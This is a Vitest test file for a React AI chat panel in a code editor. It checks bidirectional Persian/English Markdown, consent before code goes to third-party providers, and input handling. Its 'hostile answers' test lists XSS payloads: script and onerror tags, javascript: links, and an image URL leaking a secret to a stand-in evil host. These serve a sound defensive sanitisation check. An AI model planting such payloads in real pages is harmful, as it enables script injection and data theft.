// @vitest-environment jsdom
import { act, createElement } from 'react';
import { createRoot, type Root } from 'react-dom/client';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';

const colorize = vi.fn(async (code: string) => `<span class="mtk1">${code.replace(/&/g, '&amp;').replace(/</g, '&lt;')}</span>`);
vi.mock('@/features/editor/monaco/loader', () => ({
  loadMonaco: async () => ({ languages: { getLanguages: () => [{ id: 'csharp', aliases: ['C#'], extensions: ['.cs'] }] }, editor: { setTheme() {}, colorize } }),
}));
vi.mock('@/features/editor/monaco/themes', () => ({ themeForApp: () => 'kk' }));
const inserted: string[] = [];
vi.mock('../editorBridge', () => ({
  insertAtCursor: (c: string) => { inserted.push(c); return null; },
  newFileFromCode: async () => undefined,
  activeContext: () => ({ id: 'a1', kind: 'file', label: 'src/A.cs', text: 'class A {}' }),
}));
vi.mock('@/app/services', () => ({ platformReady: new Promise(() => undefined), platform: () => ({}) }));

import type { AiChunk, ChatRequest } from '../../types';
import type { RemoteAi } from '../../remote';
import { ChatMarkdown, splitBlocks } from '../ChatMarkdown';
import ChatPanel from '../ChatPanel';
import { chatStore, setChatServices, type ChatServices } from '../services';
import { MemoryChatStorage } from '../storage';

(globalThis as { IS_REACT_ACT_ENVIRONMENT?: boolean }).IS_REACT_ACT_ENVIRONMENT = true;

let host: HTMLElement;
let root: Root;
const flush = async (ms = 100): Promise<void> => { await act(async () => { await new Promise((r) => setTimeout(r, ms)); }); };
const render = async (el: ReturnType<typeof createElement>): Promise<void> => { await act(async () => { root.render(el); }); await flush(10); };
const $ = <T extends Element = HTMLElement>(s: string): T => host.querySelector(s) as unknown as T;
const button = (name: string): HTMLButtonElement => [...host.querySelectorAll('button')].find((b) => b.textContent === name || b.getAttribute('aria-label') === name)!;
const click = async (name: string): Promise<void> => { await act(async () => { button(name).click(); }); await flush(10); };

beforeEach(() => {
  host = document.body.appendChild(document.createElement('div'));
  root = createRoot(host);
});
afterEach(async () => {
  await act(async () => root.unmount());
  host.remove();
  setChatServices(null);
});

const md = (source: string, streaming = false) => createElement(ChatMarkdown, { source, streaming, actions: { chatId: 'c', messageId: 'm', onProblem() {} }, onOpenLink() {} });

describe('Persian and mixed Markdown', () => {
  it('gives every paragraph, list item and cell its own direction', async () => {
    await render(md([
      'React یک کتابخانه است.', '', 'This is English.', '',
      '- useState یک hook است', '- plain English item', '',
      '| نام | Type |', '|---|---|', '| مقدار | string value |', '',
      '## عنوان فارسی',
    ].join('\n')));
    const dirs = (s: string) => [...host.querySelectorAll(s)].map((e) => e.getAttribute('dir'));
    expect(dirs('.md > p')).toEqual(['rtl', 'ltr']);
    expect(dirs('li')).toEqual(['rtl', 'ltr']);
    expect(dirs('th')).toEqual(['rtl', 'ltr']);
    expect(dirs('td')).toEqual(['rtl', 'ltr']);
    expect(dirs('h2')).toEqual(['rtl']);
  });

  it('isolates identifiers, paths and code as left-to-right', async () => {
    await render(md('فایل src/App.cs و متد `Main()` و myValue\n\n```text\nکد\n```'));
    expect([...host.querySelectorAll('bdi[dir="ltr"]')].map((e) => e.textContent)).toEqual(['src/App.cs', 'myValue']);
    expect($('.md-code-inline').getAttribute('dir')).toBe('ltr');
    expect($('pre').getAttribute('dir')).toBe('ltr');
  });

  it('keeps fences and loose lists together when splitting for streaming', () => {
    expect(splitBlocks('a\n\nb')).toHaveLength(2);
    expect(splitBlocks('```\na\n\nb\n```')).toHaveLength(1);
    expect(splitBlocks('1. a\n\n2. b\n\n   more')).toHaveLength(1);
    expect(splitBlocks('a\n\nb\n\nc').join('\n')).toBe('a\n\nb\n\nc');
  });
});

describe('hostile answers', () => {
  const HOSTILE = [
    '<img src=x onerror="alert(1)">', '<script>alert(2)</script>', '<iframe src="https://evil"></iframe>',
    '[go](javascript:alert(3)) [data](data:text/html,x)', '![leak](https://evil.example/?k=secret)',
    '| <b onclick=x>a</b> |\n|---|\n| <svg onload=y> |', '```html\n<script>alert(4)</script>\n```', '```csharp\nvar s = "<img src=x onerror=z>";\n```',
  ].join('\n\n');

  it('creates no element, handler or request from HTML, links or images', async () => {
    await render(md(HOSTILE));
    await flush();
    expect(host.querySelectorAll('script, img, iframe, svg, b')).toHaveLength(0);
    for (const el of host.querySelectorAll('*')) for (const a of el.getAttributeNames()) expect(a.startsWith('on')).toBe(false);
    for (const a of host.querySelectorAll('a')) expect(a.getAttribute('href')).not.toMatch(/^(javascript|data):/i);
    expect(host.textContent).toContain('<script>alert(2)</script>');
    expect(host.textContent).toContain('https://evil.example/?k=secret');
  });

  it('colours finished code with Monaco, not the block that is still streaming', async () => {
    colorize.mockClear();
    await render(md('```csharp\nint a;', true));
    await flush();
    expect(colorize).not.toHaveBeenCalled();
    expect(button('Insert').disabled).toBe(true);
    await render(md('```csharp\nint a;\n```'));
    await flush();
    expect($('pre .mtk1').textContent).toBe('int a;');
    expect(button('Apply').disabled).toBe(false);
    await click('Insert');
    expect(inserted).toContain('int a;');
  });
});

// ------------------------------------------------------------------------------------------------ the panel

function services(accepted: string[], answer: (req: ChatRequest, signal: AbortSignal) => AsyncIterable<AiChunk>, enabled = true) {
  const providers = [{ id: 'kilo', name: 'Kilo', enabled, keyless: true, privacy: 'https://kilo.example/privacy' }];
  const setProvider = vi.fn(async (p: { id: string; enabled?: boolean }) => { Object.assign(providers[0]!, p); });
  const openExternal = vi.fn(async () => undefined);
  const s: ChatServices = {
    ai: () => ({
      provider: { chat: answer }, config: async () => ({ catalog: { providers, ranking: [], exclude: [] }, user: {}, secrets: {} }),
      setProvider, router: {},
    }) as unknown as RemoteAi,
    storage: new MemoryChatStorage(),
    consent: async () => accepted,
    setConsent: async (p) => { accepted = p; },
    openExternal,
  };
  setChatServices(s);
  return { setProvider, openExternal, accepted: () => accepted };
}

async function type(value: string): Promise<HTMLTextAreaElement> {
  const box = $<HTMLTextAreaElement>('textarea[aria-label="Message"]');
  await act(async () => {
    Object.getOwnPropertyDescriptor(HTMLTextAreaElement.prototype, 'value')!.set!.call(box, value);
    box.dispatchEvent(new Event('input', { bubbles: true }));
  });
  return box;
}
async function key(box: Element, k: string, init: KeyboardEventInit = {}): Promise<boolean> {
  let notPrevented = true;
  await act(async () => { notPrevented = box.dispatchEvent(new KeyboardEvent('keydown', { key: k, bubbles: true, cancelable: true, ...init })); });
  await flush(10);
  return !notPrevented;
}

describe('the panel', () => {
  it('asks for consent first and enables a provider only on request', async () => {
    const s = services([], async function* () { /* none */ }, false);
    await render(createElement(ChatPanel));
    expect(host.textContent).toContain('Your code is sent to third parties');
    expect(button('Start chatting').disabled).toBe(true);
    await click('Privacy policy');
    expect(s.openExternal).not.toHaveBeenCalled();
    await click('Open');
    expect(s.openExternal).toHaveBeenCalledWith('https://kilo.example/privacy');
    await act(async () => { $<HTMLInputElement>('.chat-provider input[type="checkbox"]').click(); });
    await flush(20);
    expect(s.accepted()).toEqual(['kilo']);
    expect(s.setProvider).toHaveBeenCalledWith({ id: 'kilo', enabled: true });
    await click('Start chatting');
    expect($('.chat-messages')).not.toBeNull();
  });

  it('a provider enabled by hand still needs consent before anything is sent', async () => {
    const chat = vi.fn(async function* (): AsyncIterable<AiChunk> { yield { type: 'done' }; });
    services([], chat);
    await render(createElement(ChatPanel));
    expect(host.textContent).toContain('Your code is sent to third parties');
    const box = await type('secret code');
    await key(box, 'Enter');
    expect(chat).not.toHaveBeenCalled();
    expect(box.value).toBe('secret code');
    // Leaving the page and trying again brings it back instead of doing nothing.
    await click('Providers and privacy');
    expect($('.chat-messages')).not.toBeNull();
    await key(box, 'Enter');
    expect(host.textContent).toContain('Your code is sent to third parties');
    expect(button('Start chatting').disabled).toBe(true);
    // Hiding the panel does not lose what was typed.
    await act(async () => root.unmount());
    root = createRoot(host);
    await render(createElement(ChatPanel));
    expect($<HTMLTextAreaElement>('textarea[aria-label="Message"]').value).toBe('secret code');
  });

  it('Enter sends, Shift+Enter does not, Stop cancels, ↑ recalls, Shift+Space makes a half-space', async () => {
    let signal!: AbortSignal;
    services(['kilo'], async function* (_r, sig) { signal = sig; yield { type: 'text', text: 'در حال پاسخ' }; await new Promise(() => undefined); });
    await render(createElement(ChatPanel));
    let box = await type('سلام');
    expect(box.getAttribute('dir')).toBe('rtl');
    expect(await key(box, 'Enter', { shiftKey: true })).toBe(false);
    expect(chatStore().getState().doc.messages).toHaveLength(0);
    await click('Attach selection or current file');
    expect($('.chat-chips').textContent).toContain('src/A.cs');
    await key(box, 'Enter');
    await flush(150);
    expect(box.value).toBe('');
    expect($('.chat-assistant').textContent).toContain('در حال پاسخ');
    await click('Stop');
    expect(signal.aborted).toBe(true);
    expect($('.chat-assistant').textContent).toContain('Stopped.');
    box = $('textarea[aria-label="Message"]');
    box.setSelectionRange(0, 0);
    await key(box, 'ArrowUp');
    expect(box.value).toBe('سلام');
    box.setSelectionRange(box.value.length, box.value.length);
    await key(box, 'ArrowDown');
    expect(box.value).toBe('');
    box = await type('می');
    box.setSelectionRange(2, 2);
    await key(box, ' ', { shiftKey: true });
    expect(box.value).toBe('می\u200c');
  });

  it('lists chats, searches them and applies the font size', async () => {
    services(['kilo'], async function* () { yield { type: 'text', text: 'پاسخ دربارهٔ كتاب' }; yield { type: 'done' }; });
    await render(createElement(ChatPanel));
    const box = await type('پرسش');
    await key(box, 'Enter');
    await flush(150);
    expect($<HTMLElement>('.chat-panel').style.fontSize).toBe('13px');
    await click('New chat');
    await click('Chats');
    expect($('.chat-list-title').textContent).toBe('پرسش');
    const search = $<HTMLInputElement>('input[aria-label="Search chats"]');
    const set = async (v: string) => act(async () => {
      Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value')!.set!.call(search, v);
      search.dispatchEvent(new Event('input', { bubbles: true }));
    });
    await set('کتاب');
    expect(host.querySelectorAll('.chat-list-item')).toHaveLength(1);
    await set('nothing');
    expect(host.querySelectorAll('.chat-list-item')).toHaveLength(0);
  });
});
